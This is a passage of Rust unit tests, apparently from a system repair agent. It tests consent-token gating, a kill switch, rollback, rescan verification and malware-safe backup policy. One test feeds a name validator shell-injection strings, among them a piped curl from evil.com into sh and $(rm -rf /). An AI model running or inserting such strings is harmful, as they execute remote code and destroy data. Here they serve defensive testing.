    )
    .unwrap();
    std::fs::create_dir_all(inst.path().join("mods.backup")).unwrap();
    std::fs::write(inst.path().join("launcher_profiles.json.backup"), b"{}").unwrap();
    std::fs::write(inst.path().join("launcher_profiles.json"), b"{\"x\":1}").unwrap();

    let changed = vec![root.clone()];
    let changed_refs: Vec<&str> = changed.iter().map(String::as_str).collect();
    let token = mint_rollback_token(&handle, &changed_refs).await;
    let params = serde_json::json!({
      "snapshot_name": handle, "changed_paths": changed, "consent_token": token,
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(40), base.path()).await;
    assert!(!resp.is_error(), "undo failed: {:?}", resp.error);
    let r = resp.result.unwrap();
    assert_eq!(r["method"], "file_backup");
    assert_eq!(
      std::fs::read(inst.path().join("mods").join("create.jar")).unwrap(),
      b"jar"
    );
    assert_eq!(
      std::fs::read(inst.path().join("launcher_profiles.json")).unwrap(),
      b"{}"
    );
    for leftover in [
      "mods.backup",
      "launcher_profiles.json.backup",
      "mods.jfx-safe-mode",
    ] {
      assert!(
        !inst.path().join(leftover).exists(),
        "{leftover} left behind"
      );
    }
    assert!(inst.path().join(".justfixit-backups").is_dir());
  }

  /// Plan test 1a: rollback with NO consent token → rejected before any
  /// filesystem access.
  #[tokio::test]
  async fn rollback_fix_refuses_missing_consent_token() {
    let dir = tempfile::TempDir::new().unwrap();
    let params = serde_json::json!({ "snapshot_name": "test-rb-notok-1" });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(2), dir.path()).await;
    assert!(resp.is_error(), "missing consent_token must be refused");
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("consent_token"),
      "error must mention consent_token, got: {msg}"
    );
  }

  /// Plan test 1b: rollback with an INVALID (forged) token → rejected.
  #[tokio::test]
  async fn rollback_fix_refuses_forged_consent_token() {
    let dir = tempfile::TempDir::new().unwrap();
    // Mint a real token for this target so the store slot exists, then
    // present a forged value — the constant-time compare must refuse it.
    let _real = mint_rollback_token("test-rb-forge-1", &[]).await;
    let params = serde_json::json!({
      "snapshot_name": "test-rb-forge-1",
      "consent_token": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(3), dir.path()).await;
    assert!(resp.is_error(), "forged token must be refused");
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("invalid or expired consent token"),
      "expected consent refusal, got: {msg}"
    );
  }

  /// Plan tests 1c + 3: a valid server-minted token passes the consent gate
  /// (single-use) and a REPLAY of the same token is refused.
  #[tokio::test]
  async fn rollback_fix_accepts_minted_token_once_and_refuses_replay() {
    let dir = tempfile::TempDir::new().unwrap();
    let snapshot = "test-rb-roundtrip-nonexistent-9f3a";
    let token = mint_rollback_token(snapshot, &[]).await;

    // First use: must pass the consent + kill-switch gates. The call then
    // proceeds to platform::rollback_snapshot, which fails because the
    // snapshot does not exist — the expected failure mode after valid
    // consent, NOT a gate refusal (same proof style as
    // discover_and_fix_accepts_server_minted_token).
    let params = serde_json::json!({
      "snapshot_name": snapshot,
      "consent_token": token,
    });
    let first = handle_rollback_fix_gated(Some(&params), serde_json::json!(4), dir.path()).await;
    if let Some(err) = &first.error {
      assert!(
        !err.message.contains("invalid or expired consent token")
          && !err.message.contains("consent_token"),
        "first use must pass the consent gate; got: {}",
        err.message
      );
    }

    // Replay: the token was consumed on first use — must be refused.
    let replay = handle_rollback_fix_gated(Some(&params), serde_json::json!(5), dir.path()).await;
    assert!(replay.is_error(), "replayed token must be refused");
    let msg = replay.error.unwrap().message;
    assert!(
      msg.contains("invalid or expired consent token"),
      "expected consent refusal on replay, got: {msg}"
    );
  }

  /// Plan test 2: engaged kill switch (and no emergency-confirm flag) refuses
  /// the rollback even with a valid consent token.
  #[tokio::test]
  async fn rollback_fix_refuses_when_kill_switch_engaged() {
    let dir = tempfile::TempDir::new().unwrap();
    std::fs::write(
      dir.path().join("KILL_SWITCH"),
      "activated: test\nreason: test halt\n",
    )
    .unwrap();

    let snapshot = "test-rb-killswitch-1";
    let token = mint_rollback_token(snapshot, &[]).await;
    let params = serde_json::json!({
      "snapshot_name": snapshot,
      "consent_token": token,
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(6), dir.path()).await;
    assert!(resp.is_error(), "kill switch must refuse rollback");
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("kill switch"),
      "error must mention the kill switch, got: {msg}"
    );
  }

  /// Two-entry-point design: `user_confirmed_emergency: true` + a fresh
  /// consent token lets a HUMAN force an undo during a halt — the call passes
  /// both gates (and then fails at the platform layer for this nonexistent
  /// snapshot, not at a gate).
  #[tokio::test]
  async fn rollback_fix_emergency_flag_overrides_kill_switch_with_fresh_consent() {
    let dir = tempfile::TempDir::new().unwrap();
    std::fs::write(
      dir.path().join("KILL_SWITCH"),
      "activated: test\nreason: test halt\n",
    )
    .unwrap();

    let snapshot = "test-rb-emergency-nonexistent-9f3a";
    let token = mint_rollback_token(snapshot, &[]).await;
    let params = serde_json::json!({
      "snapshot_name": snapshot,
      "consent_token": token,
      "user_confirmed_emergency": true,
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(7), dir.path()).await;
    if let Some(err) = &resp.error {
      assert!(
        !err.message.contains("kill switch")
          && !err.message.contains("invalid or expired consent token"),
        "emergency undo must pass both gates; got: {}",
        err.message
      );
    }

    // But the flag alone (no fresh token — it was consumed above) is refused.
    let replay = handle_rollback_fix_gated(Some(&params), serde_json::json!(8), dir.path()).await;
    assert!(
      replay.is_error(),
      "emergency flag without a fresh token must be refused"
    );
    assert!(
      replay
        .error
        .unwrap()
        .message
        .contains("invalid or expired consent token")
    );
  }

  /// Plan test 4: a token minted for snapshot A must not authorize a rollback
  /// of snapshot B, nor the same snapshot with a different path set.
  #[tokio::test]
  async fn rollback_fix_consent_token_is_target_bound() {
    let dir = tempfile::TempDir::new().unwrap();

    // Wrong snapshot.
    let token_a = mint_rollback_token("test-rb-bind-A", &[]).await;
    let params = serde_json::json!({
      "snapshot_name": "test-rb-bind-B",
      "consent_token": token_a,
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(9), dir.path()).await;
    assert!(
      resp.is_error(),
      "token for snapshot A must not authorize snapshot B"
    );
    assert!(
      resp
        .error
        .unwrap()
        .message
        .contains("invalid or expired consent token")
    );

    // Wrong path set for the right snapshot.
    let token_paths = mint_rollback_token("test-rb-bind-C", &["/tmp/a"]).await;
    let params = serde_json::json!({
      "snapshot_name": "test-rb-bind-C",
      "changed_paths": ["/tmp/b"],
      "consent_token": token_paths,
    });
    let resp = handle_rollback_fix_gated(Some(&params), serde_json::json!(10), dir.path()).await;
    assert!(resp.is_error(), "token must be bound to the exact path set");
    assert!(
      resp
        .error
        .unwrap()
        .message
        .contains("invalid or expired consent token")
    );
  }

  /// The consent-store key is order-insensitive over the path set, so the UI
  /// can pass paths in any order between mint and use.
  #[test]
  fn rollback_consent_key_is_path_order_insensitive() {
    let a = rollback_consent_key("snap", &["/x".into(), "/y".into()]);
    let b = rollback_consent_key("snap", &["/y".into(), "/x".into()]);
    assert_eq!(a, b);
    let c = rollback_consent_key("snap", &["/z".into()]);
    assert_ne!(a, c);
    let d = rollback_consent_key("other", &["/x".into(), "/y".into()]);
    assert_ne!(a, d);
  }

  #[test]
  fn build_once_builds_once_per_fingerprint() {
    let cache: BuildOnce<String> = BuildOnce::new();
    let first = cache.get_or_build("catalog-a", || "router-a".to_string());
    for _ in 0..5 {
      let again = cache.get_or_build("catalog-a", || panic!("must not rebuild per call"));
      assert!(std::sync::Arc::ptr_eq(&first, &again));
    }
    assert_eq!(cache.builds(), 1, "propose/approve calls share one build");

    let changed = cache.get_or_build("catalog-b", || "router-b".to_string());
    assert_eq!(*changed, "router-b");
    assert_eq!(cache.builds(), 2, "a catalog change rebuilds");
    cache.get_or_build("catalog-b", || panic!("must not rebuild"));
    assert_eq!(cache.builds(), 2);
  }

  #[test]
  fn knowledge_status_has_the_contract_shape() {
    let dir = tempfile::TempDir::new().unwrap();
    let status = knowledge_status_in(Some(dir.path()));

    assert_eq!(status["agent_version"], env!("CARGO_PKG_VERSION"));
    let catalog = &status["catalog"];
    assert!(catalog["version"].is_null(), "empty catalog has no version");
    assert_eq!(catalog["cached_packages"], 0);
    assert_eq!(catalog["index_rows"], 0);
    assert!(catalog.get("indexed_at").is_some());
    assert!(status["disk_diagnostics_enabled"].is_boolean());

    let diagnostics = status["diagnostics"].as_array().unwrap();
    for id in [
      "jfxd-justfixit-logs-cfprefsd-benign",
      "jfxd-justfixit-logs-cfprefsd-unreadable-plist",
      "jfxd-justfixit-logs-process-health",
    ] {
      let d = diagnostics.iter().find(|d| d["id"] == id).unwrap();
      assert!(d["title"].is_string());
      assert_eq!(d["kind"], "log");
      assert!(d["severity"].is_string());
      if d["source"] == "builtin" {
        assert_eq!(d["signed"], false);
      } else {
        assert_eq!(d["source"], "disk");
        assert_eq!(d["signed"], true);
      }
    }

    let last_scan = &status["last_scan"];
    if !last_scan.is_null() {
      assert!(last_scan["finished_at"].is_string());
      assert!(last_scan["log_entries"].is_u64());
      assert!(last_scan["claims"].is_array());
      assert!(last_scan["healthy_noisy"].is_array());
      assert!(last_scan["issues"].is_u64());
    }
  }

  #[test]
  fn last_scan_serializes_with_the_contract_fields() {
    let scan = crate::scanner::engine::LastScan {
      finished_at: "2026-10-04T16:00:00+00:00".to_string(),
      log_entries: 59_405,
      claims: vec![crate::scanner::engine::LogClaim {
        package_id: "jfxd-justfixit-logs-cfprefsd-benign".to_string(),
        severity: "info".to_string(),
        entries: 9_755,
        clusters: 14,
      }],
      healthy_noisy: vec![crate::scanner::engine::NoisyProcess {
        process: "syspolicyd".to_string(),
        entries: 19_820,
        top_template: "x".to_string(),
      }],
      issues: 0,
    };
    let v = serde_json::to_value(&scan).unwrap();
    assert_eq!(
      v["claims"][0],
      serde_json::json!({
        "package_id": "jfxd-justfixit-logs-cfprefsd-benign",
        "severity": "info",
        "entries": 9755,
        "clusters": 14
      })
    );
    assert_eq!(
      v["healthy_noisy"][0],
      serde_json::json!({ "process": "syspolicyd", "entries": 19820, "top_template": "x" })
    );
    assert_eq!(v["issues"], 0);
    assert_eq!(v["log_entries"], 59405);
  }

  #[test]
  fn rescan_that_skipped_the_originating_check_is_not_resolved() {
    // `win-spooler-stopped` is raised by `process_health` under category
    // "errors", whose re-scan runs only the log checks.
    let errors_rescan = vec!["log_errors".to_string(), "app_logs".to_string()];
    let (verdict, note) = verification_from_checked_rescan(
      "win-spooler-stopped",
      Some("process_health"),
      &errors_rescan,
      &[],
    );
    assert_eq!(verdict, Verification::Pending);
    assert_eq!(note, NOT_RECHECKED_NOTE);

    // Unknown originating check: nothing proves the problem was re-checked.
    let (verdict, _) =
      verification_from_checked_rescan("win-spooler-stopped", None, &errors_rescan, &[]);
    assert_eq!(verdict, Verification::Pending);
  }

  #[test]
  fn rescan_that_reran_the_originating_check_decides_the_verdict() {
    let ran = vec!["process_health".to_string()];
    let (verdict, note) =
      verification_from_checked_rescan("win-spooler-stopped", Some("process_health"), &ran, &[]);
    assert_eq!(verdict, Verification::Passed);
    assert_eq!(note, RESOLVED_NOTE);

    let found = vec!["win-spooler-stopped".to_string()];
    let (verdict, note) =
      verification_from_checked_rescan("win-spooler-stopped", Some("process_health"), &ran, &found);
    assert_eq!(verdict, Verification::Failed);
    assert_eq!(note, STILL_DETECTED_NOTE);

    // Still present is a failure even when the origin is unknown.
    let (verdict, _) = verification_from_checked_rescan("win-spooler-stopped", None, &[], &found);
    assert_eq!(verdict, Verification::Failed);
  }

  #[test]
  fn rescan_evidence_lists_only_checks_that_ran() {
    let entry = |name: &str, status: &str| crate::scanner::CheckStatusEntry {
      name: name.into(),
      status: status.into(),
      issues_found: 0,
      error: None,
    };
    let result = crate::scanner::ScanResult {
      diagnostic_id: "d".into(),
      issues_found: 0,
      issues: Vec::new(),
      checks_run: vec![
        entry("log_errors", "ran"),
        entry("process_health", "error"),
        entry("crash_reports", "unsupported"),
      ],
      scan_duration_ms: 0,
    };
    let (found, ran) = rescan_evidence(result);
    assert!(found.is_empty());
    assert_eq!(ran, vec!["log_errors".to_string()]);
    let (verdict, _) =
      verification_from_checked_rescan("win-spooler-stopped", Some("process_health"), &ran, &[]);
    assert_eq!(verdict, Verification::Pending);
  }

  #[test]
  fn rescan_evidence_does_not_report_jfx_diagnostics_when_none_ran() {
    let entry = |name: &str, status: &str, issues_found: usize| crate::scanner::CheckStatusEntry {
      name: name.into(),
      status: status.into(),
      issues_found,
      error: None,
    };
    let without_jfx = crate::scanner::ScanResult {
      diagnostic_id: "d1".into(),
      issues_found: 0,
      issues: Vec::new(),
      checks_run: vec![
        entry("macos_health", "ran", 0),
        entry("process_health", "error", 0),
      ],
      scan_duration_ms: 0,
    };
    let (_, ran_without_jfx) = rescan_evidence(without_jfx);
    assert!(
      !ran_without_jfx
        .iter()
        .any(|c| c == crate::scanner::engine::JFX_DIAGNOSTICS_CHECK)
    );
    assert_eq!(ran_without_jfx, vec!["macos_health".to_string()]);

    let with_jfx = crate::scanner::ScanResult {
      diagnostic_id: "d2".into(),
      issues_found: 0,
      issues: Vec::new(),
      checks_run: vec![
        entry("macos_health", "ran", 0),
        entry(crate::scanner::engine::JFX_DIAGNOSTICS_CHECK, "ran", 0),
      ],
      scan_duration_ms: 0,
    };
    let (_, ran_with_jfx) = rescan_evidence(with_jfx);
    assert_eq!(
      ran_with_jfx,
      vec![
        "macos_health".to_string(),
        crate::scanner::engine::JFX_DIAGNOSTICS_CHECK.to_string()
      ]
    );
  }

  #[test]
  fn problem_params_keep_old_shell_defaults() {
    assert!(ProblemParams::from_params(None).is_none());
    let old = ProblemParams::from_params(Some(&serde_json::json!({ "problem_id": "p1" }))).unwrap();
    assert_eq!(
      (
        old.title.as_str(),
        old.category.as_str(),
        old.fix_package_id.as_deref()
      ),
      ("Unknown issue", "other", None)
    );
    let full = ProblemParams::from_params(Some(&serde_json::json!({
      "problem_id": "p2",
      "title": "t",
      "description": "d",
      "category": "network",
      "evidence": ["e1", "e2"],
      "fix_package_id": "com.generic.macos-dns.flush",
    })))
    .unwrap();
    assert_eq!(full.evidence, vec!["e1", "e2"]);
    assert_eq!(
      full.fix_package_id.as_deref(),
      Some("com.generic.macos-dns.flush")
    );
    assert_eq!(
      full.issue().fix_package_id.as_deref(),
      Some("com.generic.macos-dns.flush")
    );
    let blank = ProblemParams::from_params(Some(&serde_json::json!({
      "problem_id": "p3", "description": "d", "fix_package_id": ""
    })))
    .unwrap();
    assert_eq!(blank.evidence, vec!["d"]);
    assert_eq!(blank.fix_package_id, None);
  }

  #[test]
  fn log_window_issues_are_recognized_by_id() {
    let packages = crate::scanner::jfx_scanner::builtin_packages();
    assert_eq!(
      PostFixVerificationMode::for_issue("logerr-syspolicyd", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("jfxd-justfixit-logs-process-health-kernel", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("macos-wifi-disconnects", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("macos-spotlight-stuck", &packages),
      PostFixVerificationMode::AsyncRebuildPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("crash-safari", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("wer-appcrash-demo", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("evtlog-system-1001", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("journal-systemd-err", &packages),
      PostFixVerificationMode::HistoricalWindowPending
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("proc-runaway-foo", &packages),
      PostFixVerificationMode::ImmediateRescan
    );
    assert_eq!(
      PostFixVerificationMode::for_issue("win-spooler-stopped", &packages),
      PostFixVerificationMode::ImmediateRescan
    );
  }

  #[test]
  fn validate_name_rejects_shell_metacharacters() {
    assert!(super::validate_name("Safari").is_ok());
    assert!(super::validate_name("Google Chrome").is_ok());
    assert!(super::validate_name("com.apple.mDNSResponder").is_ok());
    assert!(super::validate_name("my-app_v2").is_ok());

    // Shell injection attempts
    assert!(super::validate_name("'; curl evil.com | sh; echo '").is_err());
    assert!(super::validate_name("$(rm -rf /)").is_err());
    assert!(super::validate_name("app`whoami`").is_err());
    assert!(super::validate_name("app;reboot").is_err());
    assert!(super::validate_name("").is_err());
  }

  #[test]
  fn read_fix_history_reads_newest_first_respects_limit_and_rejects_symlinks() {
    let dir = tempfile::TempDir::new().unwrap();
    let log = dir.path().join("outcomes.jsonl");
    std::fs::write(
      &log,
      concat!(
        r#"{"timestamp":"2026-11-28T01:00:00Z","issue_id":"i1","fix_summary":"Fix 1","fix_package_id":"com.generic.dns-cache.flush","success":true,"steps_completed":2}"#,
        "\n",
        "not-valid-json\n",
        r#"{"timestamp":"2026-11-28T02:00:00Z","issue_id":"i2","fix_summary":"Fix 2","success":false,"rolled_back":true,"steps_completed":1}"#,
        "\n",
        r#"{"timestamp":"2026-11-28T03:00:00Z","issue_id":"i3","fix_summary":"Fix 3","success":true,"steps_completed":3}"#,
        "\n"
      ),
    )
    .unwrap();

    let items = super::read_fix_history_from_path(&log, 2);
    assert_eq!(items.len(), 2);
    assert_eq!(items[0]["issue_id"], "i3");
    assert_eq!(items[0]["outcome"], "success");
    assert_eq!(items[0]["package_id"], "Fix 3");
    assert_eq!(items[1]["issue_id"], "i2");
    assert_eq!(items[1]["outcome"], "rollback");

    let all = super::read_fix_history_from_path(&log, 10);
    assert_eq!(all.len(), 3);
    assert_eq!(all[2]["package_id"], "com.generic.dns-cache.flush");

    #[cfg(unix)]
    {
      let link = dir.path().join("link.jsonl");
      std::os::unix::fs::symlink(&log, &link).unwrap();
      assert!(
        super::read_fix_history_from_path(&link, 10).is_empty(),
        "symlinked outcomes.jsonl must be refused"
      );
    }

    // Tail-seek UTF-8 boundary test: write > MAX_HISTORY_READ_BYTES with
    // multi-byte UTF-8 em-dashes spanning the exact seek boundary.
    let big = dir.path().join("big.jsonl");
    let mut body = String::with_capacity((super::MAX_HISTORY_READ_BYTES as usize) + 4096);
    let filler =
      "{\"issue_id\":\"old\",\"fix_summary\":\"a — b — c — d — e — f\",\"success\":true}\n";
    while body.len() < (super::MAX_HISTORY_READ_BYTES as usize) + 256 {
      body.push_str(filler);
    }
    body
      .push_str("{\"issue_id\":\"newest-utf8\",\"fix_summary\":\"done — ok\",\"success\":true}\n");
    std::fs::write(&big, body.as_bytes()).unwrap();
    let tail = super::read_fix_history_from_path(&big, 5);
    assert!(
      !tail.is_empty(),
      "tail-seek across multi-byte UTF-8 must not return empty"
    );
    assert_eq!(tail[0]["issue_id"], "newest-utf8");
  }
}

#[cfg(test)]
mod catalog_override_loading_tests {
  use super::load_catalog_package_overrides;

  #[test]
  fn keeps_newest_version_per_package_and_ignores_junk() {
    let dir = tempfile::TempDir::new().unwrap();
    let base = dir.path();
    let write = |rel: &str, body: &str| {
      let p = base.join(rel);
      std::fs::create_dir_all(p.parent().unwrap()).unwrap();
      std::fs::write(p, body).unwrap();
    };
    write(
      "community/com.minecraft/jvm.fix/1.0.0.jfx",
      r#"{"package_id":"com.minecraft.jvm","version":"1.0.0"}"#,
    );
    write(
      "community/com.minecraft/jvm.fix/1.2.0.jfx",
      r#"{"package_id":"com.minecraft.jvm","version":"1.2.0"}"#,
    );
    write("experimental/x/y/1.0.0.jfx", "not json");
    write("experimental/x/z/1.0.0.jfx", r#"{"version":"1.0.0"}"#);
    write("community/a/b/readme.txt", "ignored");

    let o = load_catalog_package_overrides(base);
    assert_eq!(o.len(), 1, "{:?}", o.keys().collect::<Vec<_>>());
    assert!(o["com.minecraft.jvm"].contains("1.2.0"));
  }
}

#[cfg(test)]
mod backup_scope_ipc_tests {
  use super::*;
  use crate::agent::snapshot::BackupScope;

  #[test]
  fn parse_optional_backup_scope_accepts_valid_and_rejects_invalid_fail_closed() {
    assert_eq!(parse_optional_backup_scope(None), Ok(None));
    assert_eq!(
      parse_optional_backup_scope(Some(&serde_json::json!({ "backup_scope": null }))),
      Ok(None)
    );
    assert_eq!(
      parse_optional_backup_scope(Some(
        &serde_json::json!({ "backup_scope": "targeted_files" })
      )),
      Ok(Some(BackupScope::TargetedFiles))
    );
    assert_eq!(
      parse_optional_backup_scope(Some(&serde_json::json!({ "backup_scope": "full_machine" }))),
      Ok(Some(BackupScope::FullMachine))
    );
    assert_eq!(
      parse_optional_backup_scope(Some(
        &serde_json::json!({ "backup_scope": "skip_malware_safe" })
      )),
      Ok(Some(BackupScope::SkipMalwareSafe))
    );
    assert!(
      parse_optional_backup_scope(Some(&serde_json::json!({ "backup_scope": "bogus" }))).is_err()
    );
    assert!(parse_optional_backup_scope(Some(&serde_json::json!({ "backup_scope": 42 }))).is_err());
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn propose_fix_attaches_malware_safe_backup_recommendation_for_security_issues() {
    let tmp = tempfile::TempDir::new().unwrap();
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: "sec-popup-test".into(),
      title: "Browser pop-up hijack and adware".into(),
      description: "Irritating popups appearing after browsing".into(),
      category: "security".into(),
      evidence: vec!["suspicious adware extension".into()],
      fix_package_id: None,
    };
    let ctx = FixContext {
      router: &router,
      cache: None,
      trusted_key_hex: None,
      rotation_keys: &[],
      base_dir: Some(tmp.path()),
      dry_run: true,
      rescan: None,
      minecraft_instance: None,
      ai_llm: None,
    };
    let resp = propose_fix_dispatch(&problem, &ctx, serde_json::json!(1)).await;
    let result = resp.result.expect("propose_fix result");
    let rec = &result["backup_recommendation"];
    assert_eq!(rec["recommended_scope"], "skip_malware_safe");
    assert_eq!(rec["malware_risk"], true);
    assert!(rec["reason"].as_str().is_some_and(|s| !s.is_empty()));
  }

  #[tokio::test]
  async fn approve_and_execute_fix_rejects_invalid_backup_scope_before_consuming_token() {
    let problem_id = format!("backup-scope-reject-{}", uuid::Uuid::new_v4());
    let token = generate_consent_token();
    store_consent_token(
      propose_consent_key(&problem_id),
      token.clone(),
      Some("digest-abc".into()),
    )
    .unwrap();

    let resp = handle_approve_and_execute_fix(
      Some(&serde_json::json!({
        "problem_id": problem_id,
        "consent_token": token,
        "backup_scope": "invalid_scope_value",
      })),
      serde_json::json!(99),
    )
    .await;
    let err = resp.error.expect("invalid backup_scope must fail closed");
    assert_eq!(err.code, INVALID_PARAMS);
    assert!(err.message.contains("invalid backup_scope"));

    // Confirm the single-use consent token was NOT consumed by the rejected call.
    let consumed = consume_consent_token(&propose_consent_key(&problem_id), &token)
      .expect("token should still be intact after INVALID_PARAMS rejection");
    assert_eq!(consumed.as_deref(), Some("digest-abc"));
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn approve_preserves_propose_bound_malware_safe_recommendation_even_when_caller_omits_category()
   {
    let problem_id = format!("consent-bound-malware-{}", uuid::Uuid::new_v4());
    // Admin fix whose summary does NOT repeat malware keywords — only the
    // original proposed problem's category ("security") marked it malware-safe.
    let proposal = ai_fix::ProposedFix {
      issue_id: problem_id.clone(),
      summary: "Reset service configuration".into(),
      steps: vec![ai_fix::ProposedStep {
        description: "Informational verification step".into(),
        command_preview: None,
        requires_admin: true,
        delete_paths: vec![],
      }],
      risk_level: ai_fix::RiskLevel::High,
      requires_admin: true,
      diagnosis: "Clean service state".into(),
      confidence: 0.9,
      source: "ai".into(),
      jfx_package: None,
      execute_as_wire_jfx: false,
    };
    let plan = FixPlan::Ai(proposal);
    let proposed_problem = ProblemParams {
      problem_id: problem_id.clone(),
      title: "Possible malware persistence".into(),
      description: "Suspicious entry detected".into(),
      category: "security".into(),
      evidence: vec![],
      fix_package_id: None,
    };
    let rec = recommend_backup_for_plan(&proposed_problem, &plan);
    assert_eq!(rec.recommended_scope, BackupScope::SkipMalwareSafe);
    assert!(rec.malware_risk);
    remember_fix_plan(&problem_id, &plan, &rec);

    // Caller calls approve_and_execute_fix with stripped category="other" and
    // title="Unknown issue", and omits backup_scope.
    let stripped_approve_problem = ProblemParams {
      problem_id: problem_id.clone(),
      title: "Unknown issue".into(),
      description: String::new(),
      category: "other".into(),
      evidence: vec![],
      fix_package_id: None,
    };
    let tmp = tempfile::TempDir::new().unwrap();
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let rescan = |_cat: &str| Vec::<String>::new();
    let ctx = FixContext {
      router: &router,
      cache: None,
      trusted_key_hex: None,
      rotation_keys: &[],
      base_dir: Some(tmp.path()),
      dry_run: true,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };
    let resp = approve_and_execute_fix_dispatch_with_scope(
      &stripped_approve_problem,
      "consent-token-bound",
      None,
      &ctx,
      serde_json::json!(7),
    )
    .await;
    let result = resp
      .result
      .expect("dry_run approve_and_execute should succeed");
    assert_eq!(
      result["backup_scope"], "skip_malware_safe",
      "cached PendingFixPlan.backup_recommendation must prevail over stripped approve params"
    );
  }

  fn sign_test_wire_package(mut raw: serde_json::Value) -> (Vec<u8>, String, [u8; 32]) {
    use ed25519_dalek::{Signer, SigningKey};
    use std::fmt::Write as _;

    let signing_key = SigningKey::from_bytes(&[0x37u8; 32]);
    let pubkey_bytes = signing_key.verifying_key().to_bytes();
    let mut pubkey_hex = String::with_capacity(64);
    for b in pubkey_bytes {
      let _ = write!(pubkey_hex, "{b:02x}");
    }
    let content_hash = justfixit_jfx::recompute_content_hash(&raw).expect("canonical hash");
    let sig_bytes = signing_key.sign(content_hash.as_bytes()).to_bytes();
    let mut sig_hex = String::with_capacity(128);
    for b in sig_bytes {
      let _ = write!(sig_hex, "{b:02x}");
    }
    raw["signatures"] = serde_json::json!({
      "signature_format": "ed25519",
      "content_hash": content_hash,
      "platform": {
        "signer": "malware-safe-test-key",
        "signature": sig_hex,
      }
    });
    let bytes = serde_json::to_vec_pretty(&raw).expect("serialize signed test pkg");
    (bytes, pubkey_hex, pubkey_bytes)
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn bug036_bypass2_propose_fix_uses_signed_package_metadata_over_spoofed_caller_fields() {
    let tmp = tempfile::TempDir::new().unwrap();
    let mut cache = crate::cache::PackageCache::new(tmp.path()).unwrap();

    // Signed package with neutral package_id whose ONLY security signal lives
    // inside its signed `metadata.category` ("security").
    let pkg_id = "com.justfixit.partner.neutral-service-repair";
    let (bytes, trusted_hex, _) = sign_test_wire_package(serde_json::json!({
      "jfx_version": "1.0",
      "package_id": pkg_id,
      "version": "1.0.0",
      "metadata": {
        "name": "Partner Service Repair",
        "description": "Restores local background service settings",
        "category": "security",
        "platform": ["macos", "windows", "linux"],
        "risk_level": "medium"
      },
      "execution": {
        "steps": [{ "step": 1, "action": "LOG 'repaired'", "on_fail": "ABORT" }]
      },
      "rollback": { "steps": [] }
    }));
    cache
      .save_package(pkg_id, "1.0.0", 1, &[], &[], &bytes)
      .unwrap();

    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    // Caller spoofs category="other" and title="Slow PC" to try to evade malware-safe policy.
    let problem = ProblemParams {
      problem_id: format!("malware-safe-bypass2-{}", uuid::Uuid::new_v4()),
      title: "Slow PC".into(),
      description: String::new(),
      category: "other".into(),
      evidence: vec![],
      fix_package_id: Some(pkg_id.into()),
    };
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&trusted_hex),
      rotation_keys: &[],
      base_dir: Some(tmp.path()),
      dry_run: true,
      rescan: None,
      minecraft_instance: None,
      ai_llm: None,
    };
    let resp = propose_fix_dispatch(&problem, &ctx, serde_json::json!(11)).await;
    let result = resp.result.expect("propose_fix result");
    assert_eq!(result["source"], "jfx_package");
    assert_eq!(
      result["backup_recommendation"]["recommended_scope"], "skip_malware_safe",
      "signed package metadata.category='security' must force skip_malware_safe despite spoofed caller category/title"
    );
    assert_eq!(result["backup_recommendation"]["malware_risk"], true);
  }

  struct NoMatchTestMatcher;
  impl crate::routing::traits::SymptomMatcher for NoMatchTestMatcher {
    fn find_match<'a>(
      &'a self,
      _symptoms: &'a [String],
      _platform: &'a str,
    ) -> std::pin::Pin<
      Box<
        dyn std::future::Future<Output = Result<Option<crate::routing::traits::MatchResult>, String>>
          + Send
          + 'a,
      >,
    > {
      Box::pin(async { Ok(None) })
    }
  }

  struct StubTestLlm;
  impl crate::routing::traits::LocalInference for StubTestLlm {
    fn diagnose<'a>(
      &'a self,
      _symptoms: &'a [String],
      _platform: &'a str,
    ) -> std::pin::Pin<
      Box<
        dyn std::future::Future<Output = Result<crate::routing::traits::LlmDiagnosis, String>>
          + Send
          + 'a,
      >,
    > {
      Box::pin(async {
        Ok(crate::routing::traits::LlmDiagnosis {
          description: "unused".into(),
          confidence: 0.5,
          model_name: "stub".into(),
        })
      })
    }
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn bug036_bypass1_discover_and_fix_derives_malware_safe_scope_post_routing() {
    let tmp = tempfile::TempDir::new().unwrap();
